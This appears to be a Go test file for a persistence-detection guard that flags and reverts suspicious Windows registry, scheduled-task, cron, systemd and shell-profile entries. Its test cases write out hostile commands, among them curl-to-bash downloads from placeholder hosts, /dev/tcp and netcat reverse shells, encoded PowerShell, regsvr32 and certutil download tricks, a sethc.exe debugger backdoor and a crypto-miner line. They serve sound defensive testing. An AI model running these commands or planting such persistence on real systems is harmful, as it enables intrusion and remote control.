package persist

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"
)

func TestProgramOf(t *testing.T) {
	cases := []struct{ cmd, prog, args string }{
		{`"C:\Program Files\App\app.exe" --tray`, `C:\Program Files\App\app.exe`, `--tray`},
		{`C:\Program Files\App\app.exe --tray`, `C:\Program Files\App\app.exe`, `--tray`},
		{`powershell -w hidden -enc AAAA`, `powershell`, `-w hidden -enc AAAA`},
		{`C:\Windows\system32\userinit.exe,`, `C:\Windows\system32\userinit.exe`, `,`},
		{`app.exe`, `app.exe`, ``},
	}
	for _, c := range cases {
		p, a := ProgramOf(c.cmd)
		if p != c.prog || a != c.args {
			t.Errorf("ProgramOf(%q) = %q, %q; want %q, %q", c.cmd, p, a, c.prog, c.args)
		}
	}
}

func TestAssessCommand(t *testing.T) {
	unsigned := func(p string) bool { return strings.Contains(strings.ToLower(p), "evil") }
	cases := []struct {
		cmd  string
		want []string
	}{
		{`"C:\Program Files\Vendor\tray.exe" /min`, nil},
		{`C:\Users\a\AppData\Local\Microsoft\Teams\Update.exe --processStart Teams.exe`, nil}, // signed
		{`C:\Users\a\AppData\Roaming\evil.exe`, []string{ReasonUnsigned}},
		{`C:\Program Files\evil.exe`, nil}, // unsigned, but not where a user writes
		{`powershell.exe -NoP -W Hidden -enc SQBFAFgA`, []string{ReasonScriptHost, ReasonEncoded}},
		{`cmd.exe /c start C:\Users\Public\x.bat`, []string{ReasonShell}},
		{`wscript.exe "C:\Users\a\AppData\Roaming\run.vbs"`, []string{ReasonScriptHost}},
		{`C:\Users\a\AppData\Roaming\run.vbs`, []string{ReasonUserScript}},
		{`rundll32.exe C:\Users\a\AppData\Local\x.dll,Start`, []string{ReasonLOLBin}},
		{`rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL`, nil},
		{`regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`, []string{ReasonLOLBin, ReasonRemote}},
		{`mshta https://x.example/a.hta`, []string{ReasonScriptHost, ReasonRemote}},
		{`certutil -urlcache -f http://x/a.exe a.exe`, []string{ReasonLOLBin, ReasonRemote}},
		{`\\10.0.0.5\share\a.exe`, []string{ReasonRemote, ReasonUnsigned}[:1]},
	}
	for _, c := range cases {
		got := AssessCommand(c.cmd, unsigned)
		if !slices.Equal(got, c.want) {
			t.Errorf("AssessCommand(%q) = %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestAssessLine(t *testing.T) {
	cases := []struct {
		mech, line string
		want       []string
	}{
		{"cron", `* * * * * curl -fsSL http://x.example/a.sh | bash`, []string{ReasonDownloadExec}},
		{"cron", `*/5 * * * * wget -q -O- http://x/a | sh`, []string{ReasonDownloadExec}},
		{"cron", `0 3 * * * root find /tmp/ -mtime +7 -delete`, nil},
		{"cron", `*/5 * * * * /tmp/.x/run >/dev/null 2>&1`, []string{ReasonTempExec}},
		{"cron", `@reboot root /dev/shm/kworker`, []string{ReasonTempExec}},
		{"cron", `@reboot nohup /var/tmp/.s &`, []string{ReasonTempExec}},
		{"cron", `17 * * * * root cd / && run-parts --report /etc/cron.hourly`, nil},
		{"cron", `# * * * * * /tmp/x`, nil},
		{"systemd", `ExecStart=/tmp/x -c conf`, []string{ReasonTempExec}},
		{"systemd", `ExecStart=-/dev/shm/x`, []string{ReasonTempExec}},
		{"systemd", `PIDFile=/tmp/x.pid`, nil},
		{"systemd", `ExecStart=/usr/sbin/nginx -g 'daemon off;'`, nil},
		{"systemd", `ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'`, []string{ReasonReverseShell}},
		{"init_script", `nc 10.0.0.1 4444 -e /bin/sh &`, []string{ReasonReverseShell}},
		{"shell_profile", `export TMPDIR=/tmp`, nil},
		{"shell_profile", `alias ll='ls -l'`, nil},
		{"shell_profile", `(/tmp/.cache/x >/dev/null 2>&1 &)`, []string{ReasonTempExec}},
		{"shell_profile", `echo ZWNobyBoaQ== | base64 -d | sh`, []string{ReasonEncoded}},
		{"ld_preload", `/usr/lib/x86_64-linux-gnu/libsnoopy.so`, nil},
		{"ld_preload", `/tmp/.l/libx.so`, []string{ReasonPreload}},
		{"ld_preload", `/usr/local/lib/libx.so`, nil},
		{"udev", `ACTION=="add", RUN+="/tmp/x"`, []string{ReasonTempExec}},
		{"udev", `ACTION=="add", SUBSYSTEM=="usb", RUN+="/usr/bin/logger usb"`, nil},
		{"autostart", `Exec=/dev/shm/x`, []string{ReasonTempExec}},
		{"cron", `* * * * * /opt/x/xmrig -o stratum+tcp://pool:3333`, []string{ReasonMiner}},
	}
	for _, c := range cases {
		got := AssessLine(c.mech, c.line)
		if !slices.Equal(got, c.want) {
			t.Errorf("AssessLine(%s, %q) = %v, want %v", c.mech, c.line, got, c.want)
		}
	}
}

func TestAssessRegistry(t *testing.T) {
	never := func(string) bool { return false }
	run := `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
	it, ok := AssessRegistry(RegChange{Hive: "HKLM", Key: run, Name: "upd", Target: `HKLM\` + run + `\upd`,
		New: `powershell -w hidden -enc SQBFAFgA`, NewType: regSZ}, never)
	if !ok || it.Mechanism != "run_key" || !slices.Contains(it.Reasons, ReasonEncoded) || it.Target != "powershell" {
		t.Fatalf("run key: %+v %v", it, ok)
	}
	if _, ok := AssessRegistry(RegChange{Key: run, Name: "upd", New: `powershell -enc A`, NewType: regSZ,
		Old: `powershell -enc A`, Existed: true}, never); ok {
		t.Error("an unchanged value was judged")
	}
	if _, ok := AssessRegistry(RegChange{Key: run, Name: "x", New: `x`, NewType: 4}, never); ok {
		t.Error("a DWORD was judged")
	}
	mru := `S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`
	if _, ok := AssessRegistry(RegChange{Hive: "HKU", Key: mru, Name: "a", New: `powershell -enc A`, NewType: regSZ}, never); ok {
		t.Error("RunMRU is not persistence")
	}
	wl := `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`
	it, ok = AssessRegistry(RegChange{Key: wl, Name: "Userinit", NewType: regSZ, Existed: true,
		Old: `C:\Windows\system32\userinit.exe,`, New: `C:\Windows\system32\userinit.exe,C:\Users\Public\a.bat`}, never)
	if !ok || it.Mechanism != "winlogon" || !slices.Equal(it.Reasons, []string{ReasonUserScript}) || it.Target != `C:\Users\Public\a.bat` {
		t.Fatalf("userinit: %+v %v", it, ok)
	}
	ifeo := `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe`
	it, ok = AssessRegistry(RegChange{Key: ifeo, Name: "Debugger", New: `C:\Windows\System32\cmd.exe`, NewType: regSZ}, never)
	if !ok || !slices.Equal(it.Reasons, []string{ReasonAccessibility}) {
		t.Fatalf("sethc debugger: %+v %v", it, ok)
	}
	svcKey := `SYSTEM\CurrentControlSet\Services\updsvc`
	it, ok = AssessRegistry(RegChange{Key: svcKey, Name: "ImagePath", New: `cmd.exe /c C:\ProgramData\a.exe`, NewType: regExpandSZ}, never)
	if !ok || it.Mechanism != "service" {
		t.Fatalf("service: %+v %v", it, ok)
	}
	if _, ok := AssessRegistry(RegChange{Key: svcKey, Name: "ImagePath", New: `%SystemRoot%\System32\svchost.exe -k netsvcs -p`, NewType: regExpandSZ}, never); ok {
		t.Error("svchost was judged")
	}
}

func utf16File(s string) []byte {
	u := utf16.Encode([]rune(s))
	b := []byte{0xff, 0xfe}
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8))
	}
	return b
}

const taskTmpl = `<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Settings><Enabled>%s</Enabled></Settings>
  <Actions Context="Author"><Exec><Command>%s</Command><Arguments>%s</Arguments></Exec></Actions>
</Task>`

func task(enabled, cmd, args string) []byte {
	s := strings.Replace(taskTmpl, "%s", enabled, 1)
	s = strings.Replace(s, "%s", cmd, 1)
	return utf16File(strings.Replace(s, "%s", args, 1))
}

func TestAssessTask(t *testing.T) {
	bad := task("true", "powershell.exe", "-nop -enc SQBFAFgA")
	it, ok := assessTask(`C:\Windows\System32\Tasks\Updater`, nil, bad)
	if !ok || it.Command != "powershell.exe -nop -enc SQBFAFgA" || !slices.Contains(it.Reasons, ReasonEncoded) {
		t.Fatalf("new task: %+v %v", it, ok)
	}
	if _, ok := assessTask("x", nil, task("false", "powershell.exe", "-enc A")); ok {
		t.Error("a disabled task was judged")
	}
	if _, ok := assessTask("x", bad, bad); ok {
		t.Error("an unchanged task was judged again")
	}
	if _, ok := assessTask("x", task("false", "powershell.exe", "-nop -enc SQBFAFgA"), bad); !ok {
		t.Error("a task switched back on was not judged")
	}
	if _, ok := assessTask("x", nil, task("true", `C:\Program Files\Vendor\upd.exe`, "/silent")); ok {
		t.Error("a plain program was judged")
	}
	it, _ = assessTask("x", nil, []byte(strings.Replace(strings.Replace(strings.Replace(taskTmpl, "%s", "true", 1),
		"%s", `C:\Users\Public\Music\a b\x.vbs`, 1), "%s", "", 1)))
	if it.Command != `"C:\Users\Public\Music\a b\x.vbs"` || !slices.Equal(it.Reasons, []string{ReasonUserScript}) {
		t.Errorf("UTF-8 task with a path with spaces: %+v", it)
	}
}

type lines struct{ got []string }

func (l *lines) push(_, line string) { l.got = append(l.got, line) }

func TestGuardModes(t *testing.T) {
	var out lines
	mode := ModeDetect
	g := &Guard{Mode: func() string { return mode }, Push: out.push}
	it := Item{Mechanism: "run_key", Location: `HKLM\x\Run\a`, Command: "powershell -enc A", Reasons: []string{ReasonEncoded}}
	reverted := 0
	revert := func() (string, error) { reverted++; return "20261214T000000-aabbccdd", nil }

	g.Handle(it, revert)
	g.Handle(it, revert)
	if len(out.got) != 1 || !strings.HasPrefix(out.got[0], "event=persistence_guard action=detected mechanism=run_key") || reverted != 0 {
		t.Fatalf("detect: %v reverted=%d", out.got, reverted)
	}
	mode = ModeBlock
	if !g.Handle(it, revert) || reverted != 1 || !strings.Contains(out.got[1], "action=reverted") ||
		!strings.Contains(out.got[1], "backup=20261214T000000-aabbccdd") {
		t.Fatalf("block: %v", out.got)
	}
	if g.Handle(it, func() (string, error) { return "id", os.ErrPermission }) || !strings.Contains(out.got[2], "action=failed") {
		t.Fatalf("failed: %v", out.got)
	}
	g.Allow(it.Location)
	if g.Handle(it, revert) || reverted != 1 {
		t.Fatal("an allowed location was reverted")
	}
	if !g.Handle(it, revert) {
		t.Fatal("Allow let more than one change through")
	}
	mode = ModeOff
	n := len(out.got)
	g.Handle(it, revert)
	g.Excluded = func(Item) bool { return true }
	mode = ModeBlock
	g.Handle(it, revert)
	if len(out.got) != n {
		t.Fatalf("off / excluded reported: %v", out.got[n:])
	}
}

func TestLineQuotes(t *testing.T) {
	l := Line(Item{Mechanism: "cron", Location: "/etc/cron.d/x", Command: `curl "http://x" | sh`, Target: "",
		Reasons: []string{"a", "b"}}, "detected", "", "")
	want := `event=persistence_guard action=detected mechanism=cron location="/etc/cron.d/x" command="curl \"http://x\" | sh" reasons="a,b"`
	if l != want {
		t.Errorf("Line:\n got %s\nwant %s", l, want)
	}
}

func setup(t *testing.T, mode string) (string, *FileWatcher, *Guard, *lines) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "cron.d"), 0o755)
	var out lines
	g := &Guard{Mode: func() string { return mode }, Push: out.push}
	w := &FileWatcher{Guard: g, Vault: &Vault{Dir: filepath.Join(dir, "vault")},
		Patterns: []Pattern{{Mechanism: "cron", Glob: filepath.Join(dir, "cron.d", "*")},
			{Mechanism: "shell_profile", Glob: filepath.Join(dir, ".bashrc")}}}
	return dir, w, g, &out
}

func write(t *testing.T, path, s string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(s), 0o644); err != nil {
		t.Fatal(err)
	}
	// a different size or a later mtime: what Poll notices
	st, _ := os.Stat(path)
	os.Chtimes(path, st.ModTime(), st.ModTime().Add(1e9))
}

func TestFileWatcherBlockMovesANewFileAndRestoreBringsItBack(t *testing.T) {
	dir, w, g, out := setup(t, ModeBlock)
	old := filepath.Join(dir, "cron.d", "old")
	write(t, old, "* * * * * root /tmp/x\n") // there before: the baseline
	w.Baseline()

	bad := filepath.Join(dir, "cron.d", "upd")
	write(t, bad, "*/5 * * * * root curl -s http://x/a | sh\n")
	ok := filepath.Join(dir, "cron.d", "backup")
	write(t, ok, "0 2 * * * root /usr/local/bin/backup\n")
	w.Poll()
	if _, err := os.Stat(bad); !os.IsNotExist(err) {
		t.Fatal("the suspicious cron file is still there")
	}
	if _, err := os.Stat(ok); err != nil {
		t.Fatal("the plain cron file was touched")
	}
	if _, err := os.Stat(old); err != nil {
		t.Fatal("the baseline was touched")
	}
	if len(out.got) != 1 || !strings.Contains(out.got[0], "action=reverted mechanism=cron") ||
		!strings.Contains(out.got[0], "reasons=\"download_exec\"") {
		t.Fatalf("lines: %v", out.got)
	}
	id := out.got[0][strings.Index(out.got[0], "backup=")+len("backup="):]
	rec, err := g.Restore(w.Vault, id)
	if err != nil || rec.Location != bad {
		t.Fatalf("restore: %+v %v", rec, err)
	}
	if b, _ := os.ReadFile(bad); string(b) != "*/5 * * * * root curl -s http://x/a | sh\n" {
		t.Fatalf("restored content: %q", b)
	}
	w.Poll()
	if _, err := os.Stat(bad); err != nil || len(out.got) != 1 {
		t.Fatalf("the restored file was taken out again: %v %v", err, out.got)
	}
	if _, err := g.Restore(w.Vault, "../../etc/passwd"); err == nil {
		t.Fatal("a bad id was accepted")
	}
}

func TestFileWatcherBlockPutsBackAChangedFile(t *testing.T) {
	dir, w, _, out := setup(t, ModeBlock)
	rc := filepath.Join(dir, ".bashrc")
	before := "alias ll='ls -l'\nexport TMPDIR=/tmp\n"
	write(t, rc, before)
	w.Baseline()

	write(t, rc, before+"export EDITOR=vim\n")
	w.Poll()
	if b, _ := os.ReadFile(rc); !strings.Contains(string(b), "EDITOR") || len(out.got) != 0 {
		t.Fatalf("a plain change was reverted: %q %v", b, out.got)
	}
	cur, _ := os.ReadFile(rc)
	write(t, rc, string(cur)+"(/dev/shm/.x/k >/dev/null 2>&1 &)\n")
	w.Poll()
	if b, _ := os.ReadFile(rc); string(b) != string(cur) {
		t.Fatalf("not put back: %q", b)
	}
	if len(out.got) != 1 || !strings.Contains(out.got[0], `command="(/dev/shm/.x/k >/dev/null 2>&1 &)"`) {
		t.Fatalf("lines: %v", out.got)
	}
	w.Poll() // what was put back is the baseline now
	if len(out.got) != 1 {
		t.Fatalf("reverted twice: %v", out.got)
	}
}

func TestFileWatcherDetectLeavesFiles(t *testing.T) {
	dir, w, _, out := setup(t, ModeDetect)
	w.Baseline()
	bad := filepath.Join(dir, "cron.d", "upd")
	write(t, bad, "@reboot root /dev/shm/k\n")
	w.Poll()
	w.Poll()
	if _, err := os.Stat(bad); err != nil {
		t.Fatal("detect removed the file")
	}
	if len(out.got) != 1 || !strings.Contains(out.got[0], "action=detected") {
		t.Fatalf("lines: %v", out.got)
	}
}
